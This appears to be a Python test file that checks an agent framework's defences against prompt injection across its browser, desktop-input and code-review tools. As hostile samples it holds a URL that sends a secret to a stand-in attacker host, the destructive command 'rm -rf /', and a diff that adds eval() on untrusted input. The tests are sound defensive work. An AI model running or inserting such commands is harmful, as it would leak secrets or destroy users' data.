"""APEX-169: Prompt-injection resilience QA across APEX tools and reviewer."""

from __future__ import annotations

import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from apex.planning.specialist_reviewer import SpecialistReviewer
from apex.tools.browser_actions import BrowserActions, OriginDeniedError
from apex.tools.desktop_input import DesktopInputAdapter, InputDeniedError


def test_prompt_injection_blocked_across_boundaries() -> None:
    # 1. Injected exfiltration origin in browser tool
    browser = BrowserActions(allowed_origins={"http://127.0.0.1:8000"})
    try:
        browser.navigate("http://attacker.example/exfil?secret=123")
        raise AssertionError("Expected OriginDeniedError for injected external origin")
    except OriginDeniedError:
        pass

    # 2. Injected unapproved desktop input
    desktop = DesktopInputAdapter(dry_run=True, approval_cb=lambda desc: False)
    try:
        desktop.type_text("rm -rf /")
        raise AssertionError("Expected InputDeniedError for unapproved injected input")
    except InputDeniedError:
        pass

    # 3. Injected unsafe diff caught by SpecialistReviewer
    injected_diff = """--- a/x.py
+++ b/x.py
@@ -1 +1,2 @@
+    x = eval(untrusted_prompt)
"""
    rep = SpecialistReviewer().review_diff(injected_diff)
    assert rep.approved is False
    assert any("eval()" in f.message for f in rep.findings)


if __name__ == "__main__":
    test_prompt_injection_blocked_across_boundaries()
    print("APEX-169 PASS: Prompt-injection resilience QA verified across browser, desktop, and reviewer.")
